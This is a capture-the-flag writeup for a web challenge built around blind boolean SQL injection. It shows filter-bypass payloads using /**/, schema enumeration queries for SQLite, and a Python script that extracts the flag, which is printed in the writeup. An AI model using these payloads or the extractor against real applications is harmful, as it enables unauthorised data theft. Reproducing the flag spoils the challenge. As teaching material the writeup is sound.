# Under Influence — Official Writeup

**Category:** Web  
**Difficulty:** Easy / Medium

## Description

> Sometimes all it takes is a tiny needle to say far too much. Under the influence, what will be revealed?

---

## Flag

```text
ACM{wasnt_m3_g4ng_1_l3aked_n0th1ng}
```

## Overview

`Under Influence` is a **blind boolean SQL injection** challenge.

The application exposes a patient lookup endpoint and behaves differently depending on whether the SQL query returns a valid row. It does **not** reveal SQL errors or direct query output, so the only usable signal is whether a request succeeds or fails.

There is also a small filter in place: normal spaces are sanitized. Because of that, payloads must use alternative separators such as `/**/`.

The challenge is designed to teach:

- identifying a blind SQL injection from response behavior
- adapting to simple input filtering
- fingerprinting the backend database
- enumerating tables and columns
- extracting hidden data one character at a time

---

## Recon

The landing page hints that the interesting endpoint is: `/patient`

A normal request such as `/patient?id=1` returns a valid response, indicating that the `id` parameter controls a database-backed lookup.
Since the parameter appears numeric and directly affects the query result, it is a natural place to test for SQL injection.

---

## Confirming the SQL injection

The first step is to test whether boolean logic can be injected into the `id` parameter.

A payload that should always evaluate to true:

`/patient?id=1/**/AND/**/1=1` still returns a valid response.

A payload that should evaluate to false `/patient?id=1/**/AND/**/1=2` causes the request to fail.

This confirms that the input is being interpreted as SQL.
Because the application does not display any SQL results or error messages, this is a **boolean-based blind SQL injection**.

---

## Space sanitization bypass

The challenge hint mentions that spaces are sanitized.

A normal SQLi payload such as `/patient?id=1 AND 1=1` would be broken if spaces are removed.
To bypass this, SQL comments can be used as separators: `/**/`
So the payload becomes:`1/**/AND/**/1=1`

This survives the sanitization and remains valid SQL.

---

## Fingerprinting the database

As a black-box challenge, the database type must be inferred from the application's behavior.

A useful SQLite-specific probe is:
`/patient?id=1/**/AND/**/(SELECT/**/count(*)/**/FROM/**/sqlite_master)>0`
A successful response strongly suggests that the backend is using **SQLite**, since `sqlite_master` is the internal schema table used by SQLite.

---

## Enumerating table names

Once SQLite is suspected, table names can be extracted from `sqlite_master`.

For example, to check whether the first character of the first user-created table is `p`:

```text
/patient?id=1/**/AND/**/(SELECT/**/substr(name,1,1)/**/FROM/**/sqlite_master/**/WHERE/**/type='table'/**/AND/**/name/**/NOT/**/LIKE/'sqlite_%'/**/LIMIT/**/1/**/OFFSET/**/0)='p'
```

This works because `substr(name,1,1)` returns the first character of the selected table name. If the guess is correct, the injected condition evaluates to true and the application returns a success response.

Repeating this process character by character, and increasing the `OFFSET`, reveals the table names:

```text
patients
sedation_notes
```

---

## Enumerating column names

After discovering the `sedation_notes` table, the next step is to recover its column names.

SQLite exposes column metadata through `pragma_table_info`.

For example, to check whether the first character of the second column is `s`:

```text
/patient?id=1/**/AND/**/(SELECT/**/substr(name,1,1)/**/FROM/**/pragma_table_info('sedation_notes')/**/LIMIT/**/1/**/OFFSET/**/1)='s'
```

Repeating this process reveals the columns:

```text
id
secret
```

At this point, it is clear that the flag is stored in the `secret` column of the `sedation_notes` table.

---

## Extracting the flag

Now that the correct table and column are known, the flag can be extracted one character at a time.

For example, to test whether the first character of the secret is `C`:

```text
/patient?id=1/**/AND/**/(SELECT/**/substr(secret,1,1)/**/FROM/**/sedation_notes/**/LIMIT/**/1)='C'
```

If the response is successful, then the first character is `C`. Otherwise, another character must be tried.

This process is repeated for each position until the full flag is recovered.

---

## Solver script

```python
import requests
import string
import time

BASE = "http://127.0.0.1:5000/patient?id="
CHARS = string.ascii_letters + string.digits + "_{}-"
MAX_LEN = 80

session = requests.Session()

def is_true(payload: str) -> bool:
    while True:
        r = session.get(BASE + payload, timeout=5)

        if r.status_code == 429:
            time.sleep(1.5)
            continue

        time.sleep(0.12)
        return r.status_code == 200

flag = ""

for pos in range(1, MAX_LEN + 1):
    found = False
    for ch in CHARS:
        payload = (
            f"1/**/AND/**/"
            f"(SELECT/**/substr(secret,{pos},1)"
            f"/**/FROM/**/sedation_notes/**/LIMIT/**/1)='{ch}'"
        )

        if is_true(payload):
            flag += ch
            print(flag)
            found = True
            if ch == "}":
                print(f"[+] Flag: {flag}")
                raise SystemExit
            break

    if not found:
        break

print(flag)
```

---

## Why this works

The vulnerable query is effectively:

```sql
SELECT codename FROM patients WHERE stable=1 AND id=<input>
```

When an injected boolean condition is appended to the `id` parameter, the query only returns a row if that condition is true.

That means the application itself becomes an oracle:

* **true** condition → valid patient response
* **false** condition → failure response

By turning each guessed character into a true/false question, the hidden value can be reconstructed one character at a time.


